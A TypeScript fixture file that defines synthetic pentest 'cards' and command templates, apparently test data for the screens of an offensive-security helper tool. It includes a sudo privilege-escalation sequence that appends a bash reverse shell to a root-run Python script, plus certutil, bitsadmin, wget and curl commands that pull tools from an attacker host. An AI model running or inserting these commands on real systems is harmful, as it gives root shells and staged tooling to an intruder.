import type { CardMeta, LibraryCommand } from "../engines/library/types";

/**
 * A synthetic Arsenal library for the audit's Arsenal screens (`?library=synthetic`): made-up cards and commands in the
 * shape of the design's artboard (design spec §5.4, PrivEsc Linux › Sudo rights), never the Field Manual's. They stand in
 * for the Field Manual's built-in cards (src/audit/fieldManualData.ts); Raven's own card-less commands stay, so every
 * category still lists its "Other tools".
 */
const card = (id: string, title: string, category: string, os: CardMeta["os"]): CardMeta => ({
  id, title, category, os, stage: "privesc", file: `02-Cards/${category}/${id}.md`,
});

const cmd = (cardId: string, n: number, title: string, tool: string, template: string, over: Partial<LibraryCommand> = {}): LibraryCommand => ({
  id: `zz-${cardId}-${n}`, title, tool, template, os: "linux", runFrom: "target", goals: [], source: "field-manual", cardId, ...over,
});

export const SYNTHETIC_CARDS: CardMeta[] = [
  card("zz-capabilities", "Capabilities", "PrivEsc-Linux", "linux"),
  card("zz-cron-jobs", "Cron jobs", "PrivEsc-Linux", "linux"),
  card("zz-kernel-exploits", "Kernel exploits", "PrivEsc-Linux", "linux"),
  card("zz-nfs", "NFS no_root_squash", "PrivEsc-Linux", "linux"),
  card("zz-sudo-rights", "Sudo rights", "PrivEsc-Linux", "linux"),
  card("zz-suid", "SUID binaries", "PrivEsc-Linux", "linux"),
  card("zz-writable-path", "Writable PATH", "PrivEsc-Linux", "linux"),
  card("zz-service-perms", "Service permissions", "PrivEsc-Windows", "windows"),
  card("zz-share-sweep", "Share sweep", "Enumeration", "any"),
  // Transfer reads its methods from these two ids (TRANSFER_CARD); the commands are the Payloads-Transfer artboard's.
  card("shell-file-transfer-to-windows", "File transfer to Windows", "Shells-and-Transfers", "windows"),
  card("shell-file-transfer-to-linux", "File transfer to Linux", "Shells-and-Transfers", "linux"),
];

const WIN = "shell-file-transfer-to-windows";
const LIN = "shell-file-transfer-to-linux";
const kali = (cardId: string, n: number, title: string, tool: string, template: string, group: string, why: string) =>
  cmd(cardId, n, title, tool, template, { os: "any", runFrom: "attacker", tags: [`group:${group}`], why });
const fetch = (cardId: string, n: number, title: string, tool: string, template: string, group: string, why: string) =>
  cmd(cardId, n, title, tool, template, { os: cardId === WIN ? "windows" : "linux", tags: [`group:${group}`], why });

/** Synthetic transfer methods, in the shape Transfer reads (`group:` tags, Kali blocks then Target blocks). */
const TRANSFER_COMMANDS: LibraryCommand[] = [
  kali(WIN, 1, "Serve the Windows tools folder", "python3", "cd ~/tools/windows && python3 -m http.server {PORT}", "HTTP", "Leave it running until the download finishes."),
  fetch(WIN, 2, "Download with iwr", "iwr", "iwr -UseBasicParsing http://{LHOST}:{PORT}/{FILE} -OutFile {DEST_DIR}\\{FILE}", "HTTP", "Invoke-WebRequest, PowerShell 3+"),
  fetch(WIN, 3, "Download with certutil", "certutil", "certutil -urlcache -split -f http://{LHOST}:{PORT}/{FILE} {DEST_DIR}\\{FILE}", "HTTP", "built in, often flagged by Defender"),
  fetch(WIN, 4, "Download with curl.exe", "curl", "curl.exe -o {DEST_DIR}\\{FILE} http://{LHOST}:{PORT}/{FILE}", "HTTP", "Windows 10 1803+ and Server 2019+"),
  fetch(WIN, 5, "Download with bitsadmin", "bitsadmin", "bitsadmin /transfer zz http://{LHOST}:{PORT}/{FILE} {DEST_DIR}\\{FILE}", "HTTP", "built in, slow"),
  kali(WIN, 6, "Share the folder", "impacket-smbserver", "cd ~/tools/windows && impacket-smbserver zz . -smb2support", "SMB share", "Run it from the folder that holds the file."),
  fetch(WIN, 7, "Copy from the share", "copy", "copy \\\\{LHOST}\\zz\\{FILE} {DEST_DIR}\\{FILE}", "SMB share", "impacket-smbserver on Kali, copy from the share"),
  kali(WIN, 8, "Encode the file", "base64", "base64 -w0 ~/tools/windows/{FILE}", "Base64 paste", "Copy the one line it prints."),
  fetch(WIN, 9, "Write it back", "powershell", "[IO.File]::WriteAllBytes(\"{DEST_DIR}\\{FILE}\", [Convert]::FromBase64String(\"{B64}\"))", "Base64 paste", "no server: paste the file as text"),
  kali(LIN, 1, "Serve the Linux tools folder", "python3", "cd ~/tools/linux && python3 -m http.server {PORT}", "HTTP", "Leave it running until the download finishes."),
  fetch(LIN, 2, "Download with wget", "wget", "wget http://{LHOST}:{PORT}/{FILE} -O {DEST_DIR}/{FILE}", "HTTP", "on most distributions"),
  fetch(LIN, 3, "Download with curl", "curl", "curl -o {DEST_DIR}/{FILE} http://{LHOST}:{PORT}/{FILE}", "HTTP", "when wget is missing"),
  fetch(LIN, 4, "Make the file executable", "chmod", "chmod +x {DEST_DIR}/{FILE}", "HTTP", "Needed before you run it."),
];

export const SYNTHETIC_COMMANDS: LibraryCommand[] = [
  cmd("zz-sudo-rights", 1, "List what you can run", "sudo", "sudo -l", { goals: ["h-pe-lin-sudo"] }),
  cmd("zz-sudo-rights", 2, "Who can write the script", "ls", "ls -l {SCRIPT}", {
    why: "Your user or group with write access is enough. A path you can write to above the script counts too.",
  }),
  cmd("zz-sudo-rights", 3, "Add a reverse shell to the script", "echo",
    "echo 'import os; os.system(\"bash -c \\\"bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1\\\"\")' >> {SCRIPT}", {
      why: "Copy the script first; the cleanup list puts it back.",
    }),
  cmd("zz-sudo-rights", 4, "Run it as root", "sudo", "sudo /usr/bin/python3 {SCRIPT}"),
  cmd("zz-capabilities", 1, "Binaries with capabilities", "getcap", "getcap -r / 2>/dev/null"),
  cmd("zz-cron-jobs", 1, "System crontab", "cat", "cat /etc/crontab"),
  cmd("zz-kernel-exploits", 1, "Kernel and release", "uname", "uname -a"),
  cmd("zz-nfs", 1, "Exports from Kali", "showmount", "showmount -e {TARGET_IP}", { os: "any", runFrom: "attacker" }),
  cmd("zz-suid", 1, "Find SUID files", "find", "find / -perm -4000 -type f 2>/dev/null"),
  cmd("zz-writable-path", 1, "Show the PATH", "echo", "echo $PATH"),
  cmd("zz-service-perms", 1, "Query a service", "sc", "sc qc {SERVICE}", { os: "windows" }),
  cmd("zz-share-sweep", 1, "List shares", "nxc", "nxc smb {TARGET_IP} --shares", { os: "any", runFrom: "attacker" }),
  ...TRANSFER_COMMANDS,
];
